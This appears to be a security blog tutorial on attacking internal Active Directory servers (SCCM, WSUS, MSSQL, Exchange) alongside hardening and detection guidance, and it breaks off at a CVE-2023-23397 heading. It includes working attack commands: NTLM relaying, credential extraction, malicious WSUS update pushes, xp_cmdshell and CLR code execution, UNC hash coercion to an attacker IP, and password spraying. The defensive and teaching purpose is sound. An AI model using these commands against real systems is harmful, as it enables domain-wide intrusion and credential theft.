---
title: "Advanced AD — Attacking Internal Servers (SCCM, MSSQL, WSUS, and Exchange)"
description: "SCCM NAA, PXE, and management point relay, WSUS update hijacking, MSSQL Linked Server, xp_cmdshell, and xp_dirtree, and Exchange EWS and CVE-2023-23397 — AD internal service attacks organized by conditions, commands, hardening, and detection."
tags:
  - ActiveDirectory
  - SCCM
  - MECM
  - WSUS
  - MSSQL
  - Exchange
  - Hardening
  - OSCP
---

> [!warning] Practice only in authorized environments
> Reproduce the techniques below only in **your own lab, a GOAD/Misconfiguration-Manager lab, retired HTB machines, or a red-team scope with explicit written authorization**. SCCM's NAA/push-install accounts are **very likely domain-admin-level credentials**, and WSUS hijacking produces remote code execution on hundreds to thousands of Windows machines. MSSQL's xp_cmdshell and Linked Server chains are **privileged activity that leaves traces in production databases**, and Exchange attacks affect **mail data and the credentials of everyone in the organization**, so agree on a **rollback plan, data access scope, and conditions for replacing every password** before starting the engagement.

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: The four internal server types in AD (SCCM/MECM, WSUS, MSSQL, Exchange) are **"privileged butlers dispatched inside the domain"**. Each one can reach every endpoint machine, touch nearly every password hash, or hold the mail and credentials of the entire organization, so **"DC-level impact without touching the DC"** results.
> - **Core principle**: ① **SCCM** is **a hub that holds domain local-admin credentials** through client push, NAA, PXE boot images, and management point HTTP relay. ② **WSUS** is, if you make clients trust its update metadata, an effective remote code execution channel that allows **local admin promotion**. ③ **MSSQL** is a multipurpose corridor that combines xp_cmdshell/CLR/Linked Server/xp_dirtree to obtain **code execution, pivoting, and forced authentication** all at once. ④ **Exchange** reaches **credentials and mail data** through EWS/OWA/Autodiscover, and CVE-2023-23397 and the ProxyShell family are the historical backdrop of **unauthenticated intrusion**.
> - **Easy to miss**: ① SCCM Hierarchy Takeover means **a single site compromise affects every site**. ② Many organizations still run WSUS on **plain HTTP (80/8530)**. ③ MSSQL service accounts **run as domain users** become Kerberoastable, and the `TRUSTWORTHY` flag and `clr strict security` remain bypassable on many legacy databases. ④ Exchange Extended Protection is not enabled automatically in every version. **It is enabled by default in Exchange Server 2019 CU14 and later installations and upgrades**; for Exchange 2016 and earlier 2019 CUs, check the state with Microsoft's management script and apply it separately.
> - **Root measures**: **retire NAA, Enhanced HTTP, and EPA enforcement (SCCM), WSUS HTTPS + update signature verification + keep the `SetProxyBehaviorForUpdateDetection` default, MSSQL with `clr strict security=1`, `TRUSTWORTHY off`, and least-privilege Linked Servers, and Exchange with Extended Protection + Autodiscover network segmentation + the CVE-2023-23397 patch + organization-wide outbound SMB blocking**.

If [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]] was the path that takes machine accounts through flaws in NTLM itself, this post covers **the internal services where those credentials are stored and processed**. [[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|Advanced AD — A Complete Guide to ACL Privilege Chains and DCSync]] was centered on directory objects; this post traces **how "application layer" servers outside the directory** become AD's privileged credential vaults and ultimately connect to full domain compromise. For the Kerberos, NTLM, and DACL basics, see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]].

All commands are generalized with placeholders (`<domain>`, `<mp>`, `<dc>`, `<target>`), the example domain is `corp.local`, and the IP range is the private `10.0.0.0/24`. **This PC cannot run SCCM, WSUS, or Exchange labs, so the tool options and syntax were written against official READMEs, KBs, and research papers, and the execution results themselves are unverified**. Re-check each tool's actual options with `-h` or the official repository README. Reproduce them in the public labs in §6 "Lab environments".

---

## Internal server attack summary at a glance

| Service | Representative technique | Requirements | What you gain | Defense point to cut |
|---|---|---|---|---|
| **SCCM** | NAA credential theft (policy request) | Domain user + site access | NAA (domain) plaintext credentials | Stop using NAA, Enhanced HTTP |
| **SCCM** | Client push install account forced authentication | Client push install active | Push install account NTLM → relay | Disable client push |
| **SCCM** | Management point (MP) HTTP authentication relay | MP accepts Windows auth without EPA | Relay machine account authentication to another service | HTTPS-only or Enhanced HTTP + EPA |
| **SCCM** | PXE boot image decryption | PXE service exposed + unprotected media | Credentials inside the boot image | PXE password + TPM binding |
| **SCCM** | Hierarchy Takeover (TAKEOVER-1~8) | Varies by path (TAKEOVER-1: a domain account + MSSQL relay) | Own the whole site → code execution on every site | Tier-0 the site servers |
| **WSUS** | Fake update approval (SharpWSUSPush) | WSUS admin rights | Install an arbitrary signed PE | Minimize WSUS admins |
| **WSUS** | HTTP MITM update injection (PyWSUS) | Clients on HTTP WSUS + Responder/ARP spoof | Local admin promotion | Enforce HTTPS |
| **MSSQL** | xp_cmdshell enabled | `sysadmin` or EXECUTE rights on `xp_cmdshell` | Code execution with the service account's rights | `xp_cmdshell=0`, minimize sysadmin |
| **MSSQL** | EXECUTE AS LOGIN / impersonate | Holds `IMPERSONATE` right | Switch to another login | Review `IMPERSONATE` |
| **MSSQL** | Linked Server chain | `openquery`/`EXECUTE AT` available | Pivot to another DB server | Least privilege for linked servers |
| **MSSQL** | xp_dirtree UNC forced authentication | Access to the DB service account | Service account Net-NTLMv2 | Block outbound SMB |
| **MSSQL** | CLR assembly load | `sysadmin` + `TRUSTWORTHY on` | Arbitrary .NET code execution | `clr strict security=1` |
| **Exchange** | Autodiscover/EWS enumeration | Email address or domain user | User list, settings, credential samples | Remove external Autodiscover |
| **Exchange** | CVE-2023-23397 | Authenticated external sender | Victim Net-NTLMv2 (UNC) | 2023-03 patch + block outbound SMB |
| **Exchange** | ProxyShell/ProxyLogon | Pre-2021 security update build exposed | RCE → own the whole server | Keep supported CU/SU, re-review external OWA exposure |
| **Exchange** | PrivExchange (historical) | Exchange `WriteDACL on Domain` | DCSync rights | Revoke the ACE, hardening KB |

> [!important] The common misconception that "internal services aren't DCs, so they aren't Tier-0"
> SCCM site servers, WSUS servers, Exchange servers, and **core MSSQL instances granted sysadmin rights** should **all be classified as Tier-0**. Cases where compromising just one of them produced **domain-wide impact** have been reported repeatedly (Chris Thompson, Duane Michael, and SpecterOps SCCM research, dirkjanm's PrivExchange, etc.), and Microsoft's Tier model treats these services as **"identity systems"**.

---

## 1. SCCM/MECM — the hub that targets the entire site

### 1.1 Why a single SCCM server means the entire domain

SCCM (now MECM; Microsoft Endpoint Configuration Manager) delivers **software deployments, patches, and operating system images** to every client PC in the organization. In this process, two privileged credentials appear.

1. **Network Access Account (NAA)** — the domain account the client uses when fetching content. **Because this account's password is delivered in the client policy, it becomes "plaintext that any single domain user can extract."**
2. **Client push install account** — the account the site server uses when installing the agent on a new client. Usually it is a **domain admin** or a **local admin on the target**.

```mermaid
flowchart LR
    A["Domain user<br/>(any PC)"] -->|① Policy request| MP["Management point (MP)<br/>HTTP/HTTPS"]
    MP -->|② Policy including encrypted NAA| A
    A -->|③ Decrypt with DPAPI/device key<br/>(SharpSCCM get secrets)| NAA[(NAA plaintext)]
    NAA --> PIVOT["Pivot as local admin on other hosts"]
```

### 1.2 Site enumeration

| Purpose | Tool | Command example |
|---|---|---|
| Locate site servers/MPs in the domain | `SharpSCCM` | `SharpSCCM.exe get sites` (user-device relationships: `get primary-users`) |
| Scan for secrets in the content library | `cmloot` | `python3 cmloot.py corp.local/<user>@<mp> -cmlootinventory sccmfiles.txt` |
| Integrated attack automation/playbook | `SCCMHunter` | Check the current `find` options with `python3 sccmhunter.py -h` |

SharpSCCM official repository: <https://github.com/Mayyhem/SharpSCCM>. Re-check the full options of the usage examples with `SharpSCCM.exe -h`. `get primary-users` queries the SMS Provider WMI (`SMS_UserMachineRelationship`) and returns **"which PC this user normally uses"**, so **after phishing a specific user, you can immediately continue additional work from that user's usual PC**.

cmloot official repository: <https://github.com/shelltrail/cmloot>. It scans the **MSI files, scripts, and configuration files** accumulated in the site content library (usually `\\<sitesrv>\SCCMContentLib$`) and automatically collects **embedded passwords**.

SCCMHunter official repository: <https://github.com/garrettfoster13/sccmhunter>. A collection of recipes that automates the SCCM attack flow in a single tool. All three tools change frequently, so the commands above are **starting points for enumeration**, and before actual execution, prioritize each README/Wiki and `-h`.

### 1.3 NAA credential theft — the most common winning condition

The SCCM client agent stores policies locally protected by a **Blob** and a **device key**, and for `SharpSCCM.exe get secrets`, multiple paths have been publicly disclosed that obtain NAA plaintext with only **a domain computer account's credentials**, without local admin rights (the 2022 "Coercing NTLM Authentication from SCCM" line of research; the `CRED-1`~`CRED-8` classifications in the Misconfiguration-Manager project).

```powershell
# Remote: request the machine policy from a management point (MP) to obtain the NAA
# (needs domain computer account credentials or local admin on a client)
SharpSCCM.exe get secrets

# Local: extract from the policy stored on the client (local admin required)
SharpSCCM.exe local secrets -m disk
```

- Reference: Using the Misconfiguration-Manager [CRED-1 (NAA credential decryption)](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/attack-techniques/CRED/CRED-1/cred-1_description.md) document as-is as a checklist organizes each path.

**Why do organizations exist where the NAA is a domain admin**: Because past SCCM installation guides required "an account that can access all client resources," it was repeatedly done for operational convenience by putting it into Domain Admins. Current Microsoft documentation **explains that the NAA is not needed in most scenarios if you use HTTPS or Enhanced HTTP**. However, because there are exceptions such as SMB package-share fallback and some state migrations, first remove the dependencies and then retire the NAA.

### 1.4 Client push install account forced authentication (ELEVATE-2)

When client push install is active, the site server responds to **requests that induce it to treat an arbitrary host as a "client without the agent installed"** and **performs NTLM authentication to that host with the push install account**. If the attacker registers themselves as a new client while having `ntlmrelayx` running, **the push install account's machine account or domain admin NTLM** arrives.

```bash
# Basic idea (SharpSCCM's invoke client-push)
SharpSCCM.exe invoke client-push -t <attacker-ip>

# Receiving side (attacker): relay via HTTPS LDAPS
impacket-ntlmrelayx -t ldaps://<dc> -smb2support --delegate-access
```

- Detailed conditions and per-tool options are classified in [ELEVATE-2](https://github.com/subat0mik/Misconfiguration-Manager/blob/main/attack-techniques/ELEVATE/ELEVATE-2/ELEVATE-2_description.md), and the same play is also integrated inside SCCMHunter.

The strongest defense is **disabling client push install**. Required deployments are replaced with means whose authentication paths are controlled, such as **group policy, OSD, manual installation, and Intune**.

### 1.5 Management point (MP) HTTP → LDAPS relay

If the MP accepts HTTP and EPA is absent, you can intercept the process where the SCCM client **performs machine account NTLM authentication to the MP** in order to fetch a policy, and **relay it to the DC's LDAPS** to set up RBCD or Shadow Credentials. The prerequisite techniques are identical to those in [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|relay post §4]].

```bash
# Receive HTTP on the management point listener, then relay to LDAPS (conceptual flow)
impacket-ntlmrelayx -t ldaps://<dc> -smb2support --delegate-access \
  --no-dump --escalate-user <attacker-user>
```

- The starting point of the hardening Microsoft presents is **HTTPS-only or Enhanced HTTP**. However, **Enhanced HTTP is not the same as HTTPS-only**. It protects sensitive communication in supported scenarios with the certificate and token issued by the site, but some client communication may still be HTTP, so for the MP's IIS Windows authentication, check the supported scope and separately apply **EPA/channel binding**, and remove HTTP-only legacy settings. For a detailed guide, see Microsoft Learn's [Enhanced HTTP in Configuration Manager](https://learn.microsoft.com/en-us/mem/configmgr/core/plan-design/hierarchy/enhanced-http).

### 1.6 PXE boot image decryption — pxethief

Sites that use PXE network boot have the PXE server serve the **operating system image (WIM) and variables** via TFTP. The variable store is **encrypted in "mediavariables.dat" with an AES key**, but **the key itself is exchanged over the network**. `pxethief` intercepts this exchange and extracts the variables and embedded credentials.

```bash
# pxethief (Python): intercept network PXE exchange
pxethief 1              # Mode 1: interactive credential extraction
pxethief 2 <ipaddr>     # Mode 2: target a specific PXE server
```

- Official repository: <https://github.com/MWR-CyberSec/PXEThief>. Setting a **PXE password** and, if possible, **binding the PXE media to the TPM** is the recommendation of Microsoft's security guide.
- For boot media, you **must check the encryption option in the CM console**; an unencrypted WIM exposes the OSD variables (including domain-joined accounts) in a state close to plaintext.

### 1.7 Hierarchy Takeover — "hold the site server and you hold every site"

Once you obtain **local admin** on a site server (Primary Site Server), Server Operators-level access to WMI (SMS Provider) and the site DB (MSSQL) opens, and **SCCM script or application deployment** immediately triggers code execution on all subordinate Secondary sites and Distribution Points. The classifications are organized in Misconfiguration-Manager's TAKEOVER-1~8, and the core is that **the site server is Tier-0 equivalent to a DC**. In particular, TAKEOVER-1 needs no local admin: with only a domain account it coerces authentication from the site server's machine account and **relays it to the remote site DB (MSSQL)**.

- Reference: [Misconfiguration-Manager TAKEOVER directory](https://github.com/subat0mik/Misconfiguration-Manager/tree/main/attack-techniques/TAKEOVER).

### 1.8 Hardening

| Area | Measure |
|---|---|
| Credentials | **Stop using after removing NAA dependency**. For existing NAAs, minimize privileges, replace the password, then delete. |
| Communication | Enable **Enhanced HTTP** + **enforce EPA on all MPs**. Set site properties to accept HTTPS only. |
| Automation | **Disable client push install**. Replace with OSD/GPO/Intune. |
| PXE | Set a **PXE password** + encrypt boot media + TPM binding (for WDS integrated deployment). |
| Site servers | **Tier-0 separation**, admin PAW only, enforce LAPS, always-on EDR/SIEM monitoring. |
| Auditing | Enable SMS Provider WMI access auditing (`SMS_Site_System`, etc.) and console activity auditing. |

### 1.9 Errors and failure judgment

| Message/phenomenon | Cause | Safe judgment |
|---|---|---|
| `Policy requested by unknown client` | The client is not registered with the MP | Check the lab client's registration state; do not repeatedly request against production MPs |
| NAA result is empty | Enhanced HTTP/HTTPS in use, or NAA not configured | **May be a hardening success**. Separately check only the SMB package-share fallback setting |
| LDAP write denied after relay | LDAP signing/CBT/EPA or the target ACL blocks it | Do not weaken the setting; record that the defense worked |
| PXE responds but variables don't decrypt | PXE media encryption or new protection is applied | Instead of attempting a bypass, verify the protection state with CM console settings and logs |

### 1.10 Detection

| Signal | Source log | Pattern |
|---|---|---|
| Traces of SharpSCCM use | Windows Security 4688, Sysmon 1 | Non-standard `.NET` binary execution on client/MP + frequent WMI queries |
| Abnormal policy requests | SCCM MP IIS logs (`<CM>\Logs\MP_RegistrationManager.log`, `MP_Policy.log`) | Large volume of policy requests/errors from a single IP |
| Client push logs | `ccm.log`, `smsexec.log`, `client.msi.log` | Push attempts from unknown IPs, failure/success patterns |
| Content library scanning | File server/EDR | Large volume of reads on the `SCCMContentLib$` share |
| Site state anomalies | `statmgr.log`, `statesys.log`, Status Message Viewer | Surge in MP/DP status messages, changes in site configuration/roles |
| Privileged logons/processes | Security 4624/4625, 4672, 4688 | Abnormal network logons and management tool execution on site servers |

- Reference: [CISA/NSA — Guidance on Securing Microsoft SCCM](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-347a) — guidance for responding to SCCM compromise cases.

### 1.11 Sources (SCCM)

- Chris Thompson (Mayyhem) — [SharpSCCM](https://github.com/Mayyhem/SharpSCCM), SpecterOps: [Coercing NTLM Authentication from SCCM](https://posts.specterops.io/coercing-ntlm-authentication-from-sccm-e6e23ea8260a)
- Duane Michael (subat0mik) — [Misconfiguration-Manager](https://github.com/subat0mik/Misconfiguration-Manager)
- Garrett Foster — [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- Shelltrail — [cmloot](https://github.com/shelltrail/cmloot)
- MWR CyberSec — [PXEThief](https://github.com/MWR-CyberSec/PXEThief)
- Microsoft Learn — [Enhanced HTTP in Configuration Manager](https://learn.microsoft.com/en-us/mem/configmgr/core/plan-design/hierarchy/enhanced-http), [Deprecated/removed features in Configuration Manager](https://learn.microsoft.com/en-us/mem/configmgr/core/plan-design/changes/deprecated/removed-and-deprecated-cmfeatures)
- CISA — [AA23-347A: SCCM security advisory](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-347a)

---

## 2. WSUS — turning update trust backwards

### 2.1 Why WSUS is dangerous

WSUS relays Windows updates within the organization. Clients trust and receive the **update list (XML) and installation file URLs** that the WSUS server tells them. In this trust chain, if two points go astray, **arbitrary code execution as local SYSTEM** becomes possible.

1. The organization's WSUS server uses **HTTP (80 or 8530)** → a network intermediary can modify the metadata.
2. The attacker has obtained administrative rights on the WSUS server itself (or arbitrary file write) → can deploy an arbitrary PE as an **approved update**.

Update files require Microsoft signatures, but the core observation of the PyWSUS-line research (Context IS 2015) is that by using tricks like **"Sysinternals PSExec · signed"** — **officially signed binaries + additional arguments** — you can pass signature verification while executing arbitrary commands.

### 2.2 Update push from WSUS admin rights — SharpWSUSPush/SharpWSUS

The flow that was called **SharpWSUSPush** in early research and documentation is currently reproduced with the `SharpWSUS.exe` commands of the public repository `nettitude/SharpWSUS`. Do not mix options from similarly named forks; base it on the README of the repository below and `SharpWSUS.exe --help`.

```powershell
# SharpWSUSPush flow (concept; command example from the official README)
SharpWSUS.exe create /payload:"C:\Windows\System32\psexec.exe" `
  /args:"-s cmd.exe /c <approved-lab-command>" `
  /title:"CriticalUpdate"
SharpWSUS.exe approve /updateid:<GUID> /computername:<target.corp.local>
SharpWSUS.exe check /updateid:<GUID> /computername:<target.corp.local>
SharpWSUS.exe delete /updateid:<GUID>
```

Official repository: <https://github.com/nettitude/SharpWSUS>. The package uses **Microsoft-signed PsExec** as-is, and because it includes additional arguments in the update metadata, from the WSUS server's perspective it looks like a "signed official update."

### 2.3 HTTP update MITM — PyWSUS

If clients use **HTTP WSUS**, an attacker on the same L2 (via ARP spoofing or a combination of LLMNR/mitm6) can swap out the WSUS response and induce the installation of a **PsExec-based fake update**.

```bash
# PyWSUS: deliver a signed PsExec via a fake WSUS response and execute arbitrary commands
python3 pywsus.py -H 10.0.0.50 -p 8530 \
                  -e PsExec64.exe \
                  -c '/accepteula -s cmd.exe /c <command>'
```

Official repository: <https://github.com/GoSecure/pywsus>. As a prerequisite, **a means to intercept client traffic on the same network** (ARP spoof, mitm6, NAC not applied, etc.) is required.

### 2.4 Hardening

| Area | Measure |
|---|---|
| Transport | **Enforce HTTPS** (WSUS 8531). Disable HTTP reception. Change the client GPO `WUServer` to `https://...`. |
| Signing | Keep the default enabled state. Block or audit **LOLBins such as PsExec and CertUtil** in EDR. |
| Rights | **Minimize** WSUS administrators (the `WSUS Administrators` group). Link approvals to change-management tickets. |
| Network | Enforce **TLS certificates** between the WSUS server and clients. Trust server certificates issued by the internal CA. |
| Proxy | Keep the `SetProxyBehaviorForUpdateDetection` default (0 = use only the system proxy; no fallback to the user proxy). |

### 2.5 Errors and failure judgment

| Message/phenomenon | Cause | Safe judgment |
|---|---|---|
| Client does not connect to the fake WSUS | `WUServer`/`UpdateServiceUrlAlternate` is HTTPS, or MITM is impossible | A normal result where HTTPS verification worked |
| Update is downloaded but not executed | Executable signature/metadata verification failed | Do not turn off signature verification; check event 20 and the Windows Update log |
| WSUS approval API is rejected | The calling account is not `WSUS Administrators` | Do not attempt privilege escalation; check the scope of the approved role |

### 2.6 Detection

- Map **Microsoft-Windows-WindowsUpdateClient** event IDs 19/20 (install success/failure) with the **KB numbers of installed updates**. Unknown KB → investigate. Looking at Security 4688 and System 7045 together lets you tie together `PsExec` and service creation immediately after an update.
- **Filesystem**: check whether a **signed PsExec** has landed in the client's `%SystemRoot%\SoftwareDistribution\Download\`, and whether EDR raises an alert on **PsExec's `-s cmd.exe` invocation**.
- **WSUS server IIS logs**: abnormal requests to `ClientWebService.asmx`, custom publisher metadata patterns left by SharpWSUS.

### 2.7 Sources (WSUS)

- Nettitude — [SharpWSUS](https://github.com/nettitude/SharpWSUS)
- GoSecure — [PyWSUS](https://github.com/GoSecure/pywsus), [Blog: WSUS attacks](https://www.gosecure.net/blog/2020/09/03/wsus-attacks-part-1-introducing-pywsus/)
- Context IS (2015) — [WSUSpect](https://labs.withsecure.com/publications/wsuspect-whitepaper)
- Microsoft Learn — [Secure WSUS with the Secure Sockets Layer Protocol](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus)

---

## 3. MSSQL — a multipurpose corridor into AD

### 3.1 Enumeration

```bash
# NetExec: automatic enumeration of SPN-based MSSQL instances + authentication attempt
nxc mssql <target or cidr> -u <user> -p '<pw>' -d <domain>

# Find MSSQL instances by SPN only (LDAP filter)
nxc ldap <dc> -u <user> -p '<pw>' --query "(servicePrincipalName=MSSQLSvc/*)" "servicePrincipalName"

# SQLRecon: integrated attack automation
SQLRecon.exe /a:WinDomain /h:<host> /d:corp.local /u:<user> /p:<pw> /m:Info
```

- SQLRecon official repository: <https://github.com/skahwah/SQLRecon>. The `-m` module names include many attack modules such as **`xp_cmdshell`, `linkedlogins`, `olinkedlogins` (outbound), `enableole`, `agentcmd`, `clrexec`**.
- NetExec MSSQL protocol documentation: <https://www.netexec.wiki/mssql-protocol>.

### 3.2 xp_cmdshell — the most traditional code execution

```sql
-- Toggling the setting is required, and sysadmin rights are assumed
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /all';
```

**Revert**: Be sure to run `sp_configure 'xp_cmdshell', 0; RECONFIGURE;`. Record every server option you enabled during the engagement in your report.

### 3.3 EXECUTE AS LOGIN — impersonating a user

MSSQL has a feature to **temporarily switch to another login**. A login that holds the `IMPERSONATE` right can switch to the target login and execute commands with those rights. In many legacy systems, application service accounts are configured so that they can `IMPERSONATE` logins that hold `sa` or `sysadmin`.

```sql
-- Enumerate the targets the current login can impersonate
SELECT grantee_principal_id, grantor_principal_id, type, permission_name, state
FROM sys.server_permissions
WHERE permission_name = 'IMPERSONATE';

-- Switch to sa and escalate to sysadmin
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;
```

### 3.4 Linked Server — MSSQL → MSSQL pivot

A Linked Server is a feature where one MSSQL instance automatically connects to another instance with "stored credentials." Because the credentials are stored in plaintext or in a decryptable form, and a local sysadmin can extract them, it becomes a go-to path for **lateral movement between DB servers**.

```sql
-- Enumerate linked servers
SELECT srv.name, srv.data_source, prov.name AS provider, l.local_principal_id, l.uses_self_credential, l.remote_name
FROM sys.servers srv
LEFT JOIN sys.linked_logins l ON srv.server_id = l.server_id
LEFT JOIN sys.providers prov ON srv.provider = prov.name;

-- Execute queries remotely via openquery/openrowset
SELECT * FROM OPENQUERY([LINKED1], 'SELECT SYSTEM_USER');
-- If RPC Out is enabled, multi-stage chaining is possible
EXEC ('EXEC xp_cmdshell ''whoami''') AT [LINKED1];
```

- **Multi-stage chaining**: With the `OPENQUERY([A], 'SELECT * FROM OPENQUERY([B], ''SELECT * FROM OPENQUERY([C], ...'')')` pattern, pivot **A→B→C**. SQLRecon's `olinkedlogins` module automatically enumerates the chain.
- **MSSQL Server official**: See `sp_linkedservers`, `sp_addlinkedserver`, and Microsoft Learn's [Linked Servers](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine).

### 3.5 xp_dirtree — NetNTLMv2 capture

`xp_dirtree` (or `xp_subdirs`, `xp_fileexist`) **performs SMB authentication with the MSSQL service account** when it receives a UNC path. If an attacker specifies their own server as the UNC, they can collect the service account's **Net-NTLMv2 hash**. If the service account is a domain user, it becomes a target for Kerberos AS-REP or offline cracking. HTB's **Escape**, **Querier**, and **Giddy** are typical reproduction environments.

```sql
-- Coerce the service account's Net-NTLMv2 to the attacker's listener
EXEC xp_dirtree '\\10.0.0.50\share\a', 1, 1;

-- Receiving side (attacker)
responder -I eth0           # or impacket-smbserver / ntlmrelayx
```

### 3.6 CLR assembly — arbitrary code execution via .NET loading

```sql
-- Assumption: sysadmin + (TRUSTWORTHY on, or load the assembly safely signed)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'clr enabled', 1; RECONFIGURE;

-- If TRUSTWORTHY is on, you can register an assembly that allows external access (a level other than SAFE)
ALTER DATABASE [mydb] SET TRUSTWORTHY ON;

-- Register the assembly (via binary bytes or UNC)
CREATE ASSEMBLY [EvilAsm] FROM 0x4D5A... WITH PERMISSION_SET = UNSAFE;
CREATE PROCEDURE sp_do_evil AS EXTERNAL NAME [EvilAsm].[EvilClass].[DoEvil];
EXEC sp_do_evil;
```

- **`clr strict security=1`** (the default from SQL Server 2017 onward) **refuses to load UNSAFE/EXTERNAL_ACCESS assemblies that are not signed**. Organizations that have left this setting off are the most common vulnerability vector.
- SQLRecon's `clrexec` module automates the **in-memory CLR loading flow**.

### 3.7 Common errors table

| Message | Cause | Resolution |
|---|---|---|
| `EXECUTE permission denied on object 'xp_cmdshell'` | The caller does not have EXECUTE on `xp_cmdshell` | Switch to sysadmin via `IMPERSONATE`, or join `sysadmin` |
| `SQL Server blocked access to procedure 'sys.xp_cmdshell'` | The `xp_cmdshell` configuration value is 0 | `sp_configure 'xp_cmdshell', 1` (sysadmin required) |
| `Login failed for user 'NT AUTHORITY\ANONYMOUS LOGIN'` | SPN not registered → NTLM fallback fails | Register a Kerberos SPN, or log in explicitly with a Windows account |
| `CREATE ASSEMBLY for assembly failed because assembly ... is not authorized` | `clr strict security=1` + unsigned | Sign the assembly and register a trusted CA, or it is forbidden in that configuration environment |
| `Server 'A' is not configured for RPC` | The Linked Server's RPC Out is off | `sp_serveroption 'A', 'rpc out', 'true'` (rights required) |

### 3.8 Hardening

| Area | Measure |
|---|---|
| Roles | **Minimize sysadmin logins** (app accounts only `db_owner`/required roles). **Disable** the `sa` login. |
| Code execution | Keep `xp_cmdshell=0`, `Ad Hoc Distributed Queries=0`, `Agent XPs=0`. |
| CLR | Keep **`clr strict security=1`**, always check `TRUSTWORTHY off`. |
| Linked Server | Allow only **mappings to local logins**, forbid `self-mapping`, RPC Out defaults to Off. |
| Service account | Use **gMSA** — no need to store plaintext credentials, periodic rotation. |
| SMB outbound | **Network-block** external SMB (445) from DB servers → seal off `xp_dirtree` NTLM leakage. |
| Kerberoast | Use **strong passwords (25+ characters)** or **gMSA** for service accounts. |

### 3.9 Detection

| Signal | Source | Pattern |
|---|---|---|
| sp_configure modification | SQL Audit/Extended Events (`SERVER_OPERATION_GROUP` + statement text) | Value changes for `xp_cmdshell`, `clr enabled`, `Agent XPs` |
| Abnormal login switching | SQL Audit (`SUCCESSFUL_LOGIN_GROUP`, `SERVER_PRINCIPAL_IMPERSONATION_GROUP`) | An application login EXECUTE ASes to `sa` |
| xp_cmdshell invocation | SQL Audit, process creation 4688 | `cmd.exe`/`powershell.exe` as children of `sqlservr.exe` |
| xp_dirtree UNC invocation | SQL Audit `TRACE_CHANGE_GROUP`, SMB server 4625 | The UNC target is an external IP/non-standard host |
| CLR assembly load | SQL Audit (`SCHEMA_OBJECT_CHANGE_GROUP`) | `CREATE ASSEMBLY` with `UNSAFE` |

- Basic guide: [Microsoft Learn — SQL Server Audit](https://learn.microsoft.com/en-us/sql/relational-databases/security/auditing/sql-server-audit-database-engine).

### 3.10 Sources (MSSQL)

- Microsoft Learn — [SQL Server Audit](https://learn.microsoft.com/en-us/sql/relational-databases/security/auditing/sql-server-audit-database-engine), [Linked Servers](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine), [CLR Strict Security](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/clr-strict-security)
- Sanjiv Kawa / skahwah — [SQLRecon](https://github.com/skahwah/SQLRecon)
- NetWise / Pennyw0rth — [NetExec MSSQL protocol](https://www.netexec.wiki/mssql-protocol)
- Scott Sutherland (NetSPI) — [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) and many blog posts (Linked Server, xp_cmdshell, CLR)
- Fortra — [Impacket mssqlclient / mssqlshell](https://github.com/fortra/impacket)

---

## 4. Exchange — whoever holds the mail holds the credentials

### 4.1 Autodiscover/EWS credential enumeration

Exchange lets clients automatically discover the server URL via **Autodiscover**. If an externally exposed `autodiscover.<domain>` endpoint exists, you can verify the **domain user list** and **the validity of authenticatable users** from outside, and **MailSniper** automates this flow.

```powershell
# MailSniper (condition: only within an approved scope — no mass authentication against external services)
Invoke-UsernameHarvestEWS -ExchHostname mail.corp.local -UserList users.txt
Invoke-PasswordSprayEWS   -ExchHostname mail.corp.local -UserList users.txt -Password '<approved-test-password>'
Invoke-GlobalAddressList  -ExchHostname mail.corp.local -UserName <email> -Password '<pw>'
```

MailSniper official repository: <https://github.com/dafthack/MailSniper>. An attacker must always enumerate the **lockout policy** (bad-pwd-count → Account Lockout) and adjust the spray interval to below the policy threshold. Causing user lockouts in a production environment halts the engagement and becomes a subject of post-incident reporting.

### 4.2 Characteristics of OWA brute force

OWA once had an era where form-login responses showed **subtle time delays and header differences depending on success/failure**, making user enumeration possible. It has been largely mitigated since 2016, but the **Autodiscover + Basic Auth path** still quickly reveals whether a user is valid. In 2022 Microsoft **effectively deprecated Basic Auth** in Exchange Online, but **on-premises Exchange remains valid unless Basic Auth is explicitly turned off**.

### 4.3 ProxyShell/ProxyLogon family — overview only

| Identifier | Impact | Conditions | What to do now |
|---|---|---|---|
| **ProxyLogon** (CVE-2021-26855 + 3 others) | SSRF → arbitrary mailbox write → SYSTEM | Externally exposed OWA without authentication | Verify that the 2021-03 security update has been applied |
| **ProxyShell** (CVE-2021-34473/34523/31207) | Unauthenticated RCE | Autodiscover externally exposed | Maintain CU from 2021-07 KB5001779 onward |
| **ProxyNotShell** (CVE-2022-41040/41082) | Authenticated SSRF → RCE | Valid user credentials | Apply the 2022-11 CU |

> **Reproduction prohibited**: These three families are mostly predicated on **external exposure + unpatched OWA** in organizations, and because the operational impact is large, **detonating them externally halts the entire mail gateway**. Within OSCP/red-team scope, reproduce only in an isolated lab. Blog/research PoCs are treated only as historical reference, and **this article does not provide PoCs**.

- Original sources: [Microsoft Security Response Center — ProxyLogon blog](https://msrc.microsoft.com/blog/2021/03/multiple-security-updates-released-for-exchange-server/), [DEVCORE — ProxyShell](https://devco.re/blog/2021/08/06/a-new-attack-surface-on-MS-exchange-part-1-ProxyLogon/), etc.

### 4.4 CVE-2023-23397 — Outlook external notification leak

